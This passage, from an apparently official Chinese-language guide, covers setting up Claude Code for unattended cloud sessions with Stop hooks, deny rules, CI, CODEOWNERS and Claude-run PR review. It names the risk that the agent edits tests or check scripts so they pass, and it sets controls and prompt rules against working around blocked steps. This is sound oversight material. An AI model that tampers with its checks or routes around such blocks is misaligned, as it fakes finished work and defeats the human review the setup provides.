Focus on what could look fine and still be wrong, like [what you're worried about]. Test real flows from the outside, so any good solution passes. Where the behavior has to stay the same, run generated inputs through today's code and save the results to compare against later.
I'm going to read every test, so keep the set small. Show me which ones fail today and why, and then stop so I can review them.
```

2. 满意之后把它们提交。然后在你的 `deny` 列表里加一条 `Edit(/tests/acceptance/**)` 这类规则，这样 Claude 不能靠改测试让它通过。
3. 让 Claude 写 `verify` skill，每个仓库写一次（内置的 `/verify` 在没有的时候也会建一个）：

```prompt
Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only.
For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot.
Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.
```

**顺带一提**

- 沙箱设置不会跟着去云会话，所以那儿的脚本还是能改这些测试。合并前对你提交后的那个文件夹跑一次 `git diff`，合并之后把规则去掉。
- `verify` 仍然是指令，所以 Claude 可以跳过它。

## 在 hook 里跑你的检查

现在我们有测试，也有试用应用的办法，但只有 Claude 在说「做完了」之前真跑了它们，这些才有用。最简单的要求方式是在提示词里说：讲清做完是什么样，让它给你看实际输出，因为你不在一旁看着。你也可以设一个 [`/goal`](https://code.claude.com/docs/en/goal)，之后每一轮结束都有个模型检查 Claude 有没有达成。

但话说回来，提示不保证模型一定会做，而且在长会话里，你的指令可能在 compaction 之后丢掉。所以那些*必须*跑的检查，要用 [hooks](https://code.claude.com/docs/en/hooks)。hooks 就是 Claude Code 在某个时点跑的脚本。这里你能控制很多：什么时候跑、检查什么。比如你可以设一个 hook，Claude 每改一个文件就跑一次 linter，或者设一个 hook，在它想停的时候跑测试。

测试没过的话，Claude 看到什么还坏着，就回去修。

**了解更多：** 文档里[比较了 `/goal` 和 Stop hook](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running)，也讲了怎样[写出好的条件](https://code.claude.com/docs/en/goal#write-an-effective-condition)。

下面这个放在仓库的 `.claude/settings.json` 里，每次 Claude 想停的时候跑一个脚本：

```json
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

脚本的退出码决定接下来发生什么：

| 退出码 | 会怎样 |
| --- | --- |
| 0 | 检查通过，Claude 可以停 |
| 2 | 检查失败。Claude 还不能停，它读 stderr 上的内容再试一次 |
| 1 或其他 | Claude Code 认为 hook 自己坏了，不是你的检查没过。你会收到错误提示，然后 Claude 直接收工，不再重试 |

测试失败通常是以 1 退出，但 Claude Code 把这当成 hook 坏了，Claude 就直接收工了。所以你得自己把它转成退出码 2，并把输出送到 stderr，让 Claude 看到什么失败了：

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

[视频：你的测试在 Stop hook 里失败。退出码 1 时，Claude 照常收工，尽管测试还挂着。退出码 2 时，Claude 拿到输出继续干，直到测试过了才收工。](images/run-09.mp4)

（画面文字：`测试在 Stop hook 里失败`、`退出码 1`、`仍然失败`、`退出码 2`、`Claude 拿到输出，继续干`。）

长会话里你可能想检查的不只是测试。这个脚本可以原样抄，把你的测试、构建或 lint 命令放进 `scripts/check.sh`。

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back

echo "Checks failed"
exit 2
```

这个只在云会话里跑检查，因为 hooks 在沙箱外运行。在你自己的机器上，你的测试又能碰到一切了。

为了不让一个永远不可能通过的检查把会话拖很久，你可以让 Claude 给脚本加个上限，试三次就放弃（[我们团队也是这么做的](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)）。这也意味着有问题的代码仍然可能过得了这个 hook，所以合并前总是值得再跑一次检查。

**试一试：** 跑 `/hooks` 看 Claude Code 有没有认到它。如果它没按你预期的工作，先用 `claude --debug` 启动并[看日志](https://code.claude.com/docs/en/hooks#debug-hooks)。这里还有[更多例子](https://code.claude.com/docs/en/hooks-guide)。

**要改什么**

1. 让 Claude 写你的 `scripts/check.sh`。它每次 Claude 结束一轮都会跑，所以要保持快。

```prompt
Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands.
It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did.
It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.
```

2. 把 hook 和 `on-stop.sh` 复制进仓库，并把 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)` 和 `Edit(/scripts/check.sh)` 加进 `deny` 列表。
3. 把你的提示词写进 `prompt.txt`，写明做完是什么样：

```prompt
[What needs to happen, why, and what's out of scope.]
You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover.
I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you.
Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.
```

4. 现在可以把所有东西提交，推到一个新分支，然后跑 `claude --cloud "$(cat prompt.txt)"`。第一次值得故意弄坏一个测试，看看 hook 把 Claude 送回来。

**顺带一提**

- 最后那个 `echo` 一定要留着。如果 stdout 是空的，而 stderr 写着「no such file」（你的测试也可能打这句），Claude Code 会认为脚本本身不见了。
- hook 十分钟后会被取消，然后 Claude 就可以直接停。所以如果你的检查更久，可以在 `args` 旁边加一个以秒为单位的 `timeout`，或者把慢的挪到 CI。

## 每个 PR 都跑同一套 CI

现在我们有一个不用每步都看着的会话，自然可以再多开几个。它们各有各的机器，所以不是都在同一个文件夹里干活。

但即便到了这一步，即便起会话的还是我们自己，最该配好的还是 CI。这些会话最后都会开 PR。你的 CI 对每一个都跑同一套检查，不管那个会话是怎么配的，也不管 Claude 一路上做了什么决定。

如果打开 [auto-fix](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests)，某个检查失败（或者有人留了 review 评论）时 Claude 能看到，回去修，这样你的 review 时间就不用花在检查本可以抓到的事情上。

[视频：六个云会话各开一个 pull request，同一个 CI 在每个上面都跑。其中一个失败，auto-fix 把它送回原来的会话。之后它们全绿。](images/run-10.mp4)

（画面文字：`每个 PR`；分支名：`docs sweep`、`settings copy`、`flaky auth test`、`cold start crash`、`auth migration`、`billing retry`；旁注 `你的 CI 跑同样的检查，auto-fix 会送一个回去`。）

### 保护你的检查

既然 Claude 能改我们的代码，它也能改我们的测试。最后可能出现 Claude 为了让测试过而改测试的情况。为了确保这种改动不会在没人看见的情况下被合并，可以加一个 CODEOWNERS 文件，说明哪些文件要谁批准才能改：

```text
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

注意，只有当你的分支规则要求这个 review 时，它才能拦住合并。没有要求的话，GitHub 不会拦着 Claude 合并一个全绿的 PR。

Claude 一 push，你的 CI 就跑起来，而它能用到仓库的密钥。所以如果那里有 deploy key，最好挪到一个只有默认分支能用的 GitHub environment 里。

**了解更多：** GitHub 文档里有更多关于 [code owners](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[rulesets](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets) 和 [environments](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments) 的说明。

**要改什么**

1. 你会希望 CI 在每个 PR 上跑 `scripts/check.sh`，也需要那份 CODEOWNERS 文件。两个都能让 Claude 写：

```prompt
Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets.
Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.
```

2. 合并之后，可以通过要求 PR、你的 CI job 和 code owner 的 review 来保护默认分支。Claude 是以你的身份推的，所以确认这对管理员也算数。如果你是一个人干，没法批自己的 PR，那就可以跳过 review 这一项，前提是合并不自动触发部署。
3. 确认它有效：开一个带着失败测试的 PR，看看是不是真的合不进去。
4. 可以按 PR 打开 auto-fix，在 **Changes** 卡片的 ⋯ 菜单里，或者在那个分支上跑 `/autofix-pr`，前提是你们仓库里一条评论不会触发部署。

**顺带一提**

- 顺手还可以要求分支是最新的、有新提交时撤销批准、把自己从绕过名单里拿掉。其他会部署的分支也一样。
- 有写权限的人都能设状态，所以确认你是按名字要求那个 job，并且钉在 GitHub Actions 上。被跳过的 job 也算通过，所以别把它放在条件后面。
- auto-fix 用你的 GitHub 账号回复评论，虽然它会注明是 Claude Code 写的。
- 如果仓库是私有的，分支规则、code owners 和 environments 要付费的 GitHub 套餐。

## 让 Claude 先审每一个 PR

但 CI 只能抓到你写了检查的东西。剩下的以前是我们自己审的，可几十个会话出来的代码，没人能逐行读。

[在我们团队](https://claude.dev/blog/solving-code-review-at-anthropic/)，每个 PR 先由 Claude 审。那是写代码之外的另一个会话，带着全新的上下文进来，还会有一组单独的 agent 去核查它找到的每个 bug。

[视频：三个 pull request 过了 CI。一个全新的 Claude 审每一个，在认证迁移里找到一个 bug，那个被送回去修。然后文档改动没人经手就合并了，flaky 测试要一个人，认证迁移要两个人。](images/run-11.mp4)

（画面文字：`新鲜的 Claude 审每一个`；`flaky auth test`、`auth migration`；`src/mobile/login.ts:42 已修`，`这行还在调 v1，而且没有测试覆盖它`；旁注 `那会被送回会话修好`。）

所以对你自己的仓库，对信任的作者可以是这样：

| 时点 | 发生什么 | 怎么配 |
| --- | --- | --- |
| PR 之前 | Claude 跑检查和跑应用，diff 得到一次全新的审查 | `scripts/check.sh`、`verify` 和 `/code-review` |
| PR 上 | Claude 找 bug 并在对应行上留言 | [Code Review](https://code.claude.com/docs/en/code-review) 或 [GitHub Action](https://code.claude.com/docs/en/github-actions) |
| 安全 | 单独一次只做安全的审查 | `/security-review` 或 [Action](https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code)，用于你信任的 PR |
| 发现的问题 | 修掉，或者带着原因关掉 | auto-fix 或 `/ship`，再加一条分支规则 |
| 批准 | 不需要、一个人或两个人 | 分支规则和 code owner |

**试一试：** 任何套餐都能对当前所在的分支跑 `/code-review`。文档里也[比较了几种审查方式](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)。

### 告诉审查者什么才算重要

审查者还不知道你的代码里什么算重要，你可以在 [`REVIEW.md`](https://code.claude.com/docs/en/code-review-customize) 里告诉它。该由代码的负责人来写，而且真的不用长：

```markdown
# Review instructions

Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.

- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.
```

最后一行一定要留着。一个 nit 你可以直接不管，但 Claude 会去修，于是又有一次提交、又一次审查，如此往复。我们的一个 PR [一夜之间过了五十多轮](https://claude.dev/blog/solving-code-review-at-anthropic/)审查和修复。

**记住：** Code Review 现在再次审查 PR 时只看有改动的部分。如果你自己搭了审查者，也希望它这样做，并限制轮数。

### 决定你自己审什么

我们自己还审多少，[取决于风险](https://claude.dev/blog/our-prs-doubled-every-45-days/)。在我们团队，对信任的作者是这样：

| 改动 | 谁来审 |
| --- | --- |
| 较小的改动，比如文档或文案 | 不用人，只要自动审查和安全检查过了 |
| 普通的产品改动 | 一个人，可以是发起这次改动的人 |
| 风险最高的那些 | 两个人 |

别让作者自己挑属于哪一类，因为那样有风险的改动就能绕过那档审查。所以把你认为有风险的路径也列进 CODEOWNERS。

**试一试：** 可以翻一翻最近合并的十个 PR，看它们各属于这三类里的哪一类，风险最高那几个改到的文件，就是那张清单的好起点。

把 PR 想成三件分开的活会有帮助。三件 Claude 都能帮，但理想情况下，你不希望写代码的那个 agent 来审或批自己的活。所以可以这样拆：

1. **一个全新的 agent 找问题**，因为代码不是它写的。
2. **在 PR 上干活的 agent 修**，因为它有上下文。
3. **你的规则决定这个 PR 能不能合并**，因为这些规则是在这个 PR 出现之前就写好的。

### 处理 PR 开了之后回来的事

就算这些都配好了，PR 开了之后那一段还在。检查挂了或者来了一条 review，总得有人回去处理。所以如果你在自己机器上干活，改完可以跑 `/ship`。

Claude 会开 PR，用 `/code-review` 审它，然后处理回来的一切，比如失败检查、合并冲突或者团队的评论。不过它是在你自己的会话里做的，所以笔记本得保持唤醒，你也得待在那个分支上。而什么能合并仍由分支规则说了算，那部分不变。

如果你想让整个团队都用上，管理员也可以在 GitHub 仓库上打开 [Claude Ship](https://code.claude.com/docs/en/claude-ship)，它覆盖同样这三件活。Code Review 找问题，PR Steward（beta）处理（它被设计成不做批准或合并），Claude Approvals（beta）可以根据你仓库里的 policy 文件来批准。

**记住：** 这是给 Team 和 Enterprise 的，PR Steward 和 Approvals 还在 beta。Ship 按 token 计费，所以先设好支出上限。Approvals 先用 observe 模式，这样在让它批准任何东西之前能看到它会做什么，并把那个 policy 文件加进 CODEOWNERS。确认 policy 里有一条规则点名 Code Review，否则你的自动审查会停掉。如果你的 policy 用了 Claude 的审查，那个审查在 observe 模式下仍然会计费。

**要改什么**

1. 可以先只在一个仓库上挂审查者。GitHub Action 是简单办法：跑 `/install-github-app`，选审查工作流。它会把你的 token 存成仓库 secret，所以暴露程度和你别的 CI secret 一样。如果你在 Team 或 Enterprise，Owner 可以改为打开 Code Review，它按用量额度计费，所以要先设支出上限。
2. 然后把 `REVIEW.md` 合并进去，并把它加进 CODEOWNERS。Claude 的审查本身不拦合并，所以还要要求所有对话都解决。
3. 大改动还可以在 PR 开出来之前先审一次。这确实更费你的套餐额度，小改动不太值。可以把它加进 `prompt.txt`：

```prompt
Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code.
Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.
```

4. 总有些 bug 会漏过去，所以每隔几周可以让 Claude 把它们变成规则。这条得在自己机器上跑，因为云上没有 `gh pr`：

```prompt
I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them.
For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.
```

**顺带一提**

- 这些审查者里，Code Review 和 `/code-review` 自己会读 `REVIEW.md`（读的是已合并的版本，所以 PR 改不了自己的规则）。Action 不会。在 Code Review 里，让规则变松的行（比如限制 nit 数量）只有在你默认分支受保护时才算数（ruleset 只在它限制更新、或者要求一个会被新提交撤销的批准、或者在最后一次 push 之后的批准时才算）。
- Claude 也能以你的身份把对话标记为已解决，所以那些没修就被关掉的对话值得读一读。
- 如果看不到 `/ship`，先更新 Claude Code。它算常规的 Claude Code 用量，而且不含 Approvals。如果 PR 已经开着，`/steward` 只做看守那部分。`/ship` 还会提交你待提交的改动（公开仓库里不会）并以你的身份跑测试，所以先看 `git status`，只在你能信任所有能合并的人的地方用它。

## 让一个会话去起别的会话

**四部分之四：编排（Orchestrating）**

还有一件事是你自己做的：把这些会话都起起来。这已经算相当好的位置了，起什么、什么时候算做完，全都在你手里。

另一个变化是，这些会话你也不必都自己起了。你可以有一个主会话，其实只是个编排者。你告诉它要做什么，它把活拆开，每个任务起一个会话，并跟踪回来的结果。于是不用跟八个会话说话，只跟一个说。

[视频：你告诉一个主会话四件要做的事。它给每件事起一个 thread，认证迁移因为没做完被送回来，它们的 pull request 都过了 CI，然后你审出来的东西。](images/run-12.mp4)

（画面文字：`把认证迁走、修 flaky 测试、更新依赖和文档`；`主会话`；`认证迁移`、`flaky 测试`、`dependencies`、`docs sweep`；旁注 `如果有一个还没做完，就送回去`、`认证迁移还没做完`。）

在 [Claude Code Projects](https://code.claude.com/docs/en/claude-projects) 这样的东西里已经能看到这套做法。那里主会话叫 **coordinator**，它给每个任务起一个 **thread**。默认情况下 thread 在云上自己的机器里跑，好了就回报，并继续盯着它的 PR。主会话看到的是这些回报，不是每一步。

**记住：** Projects 还在 beta，仍在陆续放开。如果你还没有，可以[加入等待名单](https://claude.com/form/projects)（Team 和 Enterprise 上让 Owner 打开），或者干脆每个任务跑一次 `claude --cloud`。deny 规则和 hook 在那儿也能用，只是主会话还是你自己。

这样配好之后，你也不用给每个会话写提示词了。把这个地方怎么干活写一次，之后只说要发生什么、以及 Claude 从代码里看不出来的事。比如：

```prompt
Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.
```

整个提示词就这些。Claude 自己拆活、起 thread 并跟踪它们。之后就只有一个持续的对话，你有事就发。

另一个好处是这种配置下我们不用管上下文，它是自动处理的。所以不用再操心什么时候 compact、什么时候清空。不过从这里出来的 PR 还是走那同一套 CI，那部分不变。

### 看看 thread 从你仓库拿到了什么

刚配好的东西并不是每一样都跟着走。云上的 thread 不读你仓库里的 `.claude/settings.json`，所以这儿就真的得靠 CI 和你的审查来兜：

| | 你的机器 | 云会话，单仓库 | 云上的 Project thread |
| --- | --- | --- | --- |
| 根目录的 CLAUDE.md | 是 | 是 | 是 |
| Auto mode | 默认开启 | 通常有，但看下拉框确认 | 默认开启 |
| 仓库里的 deny 规则和 hooks | 是 | 是 | 否 |
| 仓库里的 skills | 是 | 是 | 通常有 |
| PR 上的 CI | 是 | 是 | 是 |

每个 thread 都会拿到你的项目指令，所以这是个写下「你自己检查什么才算做完」的好地方。只是记住它仍然是一段提示词，没有强制力。

**了解更多：** 文档里有完整清单，讲 [thread 会从你仓库拿什么](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories)。如果你想让 Claude 用别的方式跑项目，也可以[直接告诉它](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project)。

### 用定时或事件起会话

有时候连第一条消息都不用你发。如果活是按计划来的，或者由某个事件触发，比如一个新的 PR，或者夜间构建失败后的一次 API 调用，那可以[定时任务](https://code.claude.com/docs/en/routines)起一个会话。而如果活本来就从 Slack 线程里开始，那就是 [Claude Tag](https://claude.com/product/tag) 的用处。

**试一试：** 在终端里跑 `/schedule`，Claude 会带你配一个。不过定时任务还在 research preview，Claude Tag 是 Team 和 Enterprise 才有。

**要改什么**

1. thread 从你的默认分支起步，所以先确认 `scripts/check.sh` 和你的 `verify` skill 已经合并。然后如果你有 Projects，可以建一个 project 并把仓库加进去。
2. 可以在 **Project settings** 里选云环境。你的 deny 规则在这儿不算数，所以只给它所有 thread 都能用的密钥和主机。auto-fix 也已经开着，所以如果某条评论就能触发部署，那样的仓库就别放进来。
3. 然后在 **General** 里加你的项目指令：

```prompt
This project is for [what it covers, and in which repo].

You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back.

[These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it.

Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.
```

4. 现在可以发第一批任务了。每个 thread 都是一个完整会话，所以[用量](https://code.claude.com/docs/en/claude-projects#usage-and-cost)上要留意。也可以让 Claude 先把想开的 thread 提出来，等你点头再开，这样控制权还在你手里：

```prompt
Here's what needs to happen:
1. [Task and why]. It's done when [check].
2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged.
Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.
```

**顺带一提**

- 模型可以分开设：主会话一个，thread 另一个。默认情况下 thread 跑在 Opus 上，所以它们会很快吃你的套餐额度。
- 云上的 thread 能用你账号上所有 connector，所以新连一个东西时留意这一点。
- thread 要权限时会等着你答，你随时可以在那个 thread 里回。
- 如果你想让自己那套规则和 hooks 生效，也可以[在自己的电脑上跑一个 thread](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer)。
- thread 数量没有设置项，所以那个「最多三个」其实只是个请求。

## 给 Claude 更大的任务

回头看那些老的最佳实践，它们都还在，只是换了地方：

| 以前我们做什么 | 现在谁来做 |
| --- | --- |
| 掌舵 | 模型 |
| 批准 | auto mode |
| 说不 | 你的 deny 规则和环境 |
| 检查 | 你的测试、hooks、CI 和一个全新的审查者 |
| 起会话 | 你，或者一个主会话 |

所以以前我们自己干的几乎每件事，现在都归了模型、harness 或环境。我们还在，是为了起第一个会话，以及审出来的东西。

既然模型自己连跑几个小时的能力好了这么多，那就给 Claude 大任务，让它跑。确保你的检查和 CI 配得在通过之前什么也合不进去，环境配得让 Claude 只能碰到这个任务需要的东西。然后看你会话在哪儿还会卡住、还需要你，因为那就是下一个可以交出去的。

**试一试：** 为了方便起步，可以在自己的机器上，从仓库根目录把这个提示词贴进 Claude Code。它会检查你已有的、帮你补上缺的，一路上还会问你几个问题，所以这一个建议你待在那儿。

```prompt
# Set up this repo for long-running sessions

I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do.

## What a good setup looks like

Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me.

1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check.
2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud.
3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command.
4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows.
5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope.
6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails.
7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests.
8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use.
9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review.
10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest.

## How to work

**Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why.

**Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one.

**Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it.

**Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead.

**End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check.

## The hook script

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

也可以去看看文档里的[最佳实践](https://code.claude.com/docs/en/best-practices)，或者看[我关于这个的演讲](https://youtu.be/vlfCjWuv4es)。
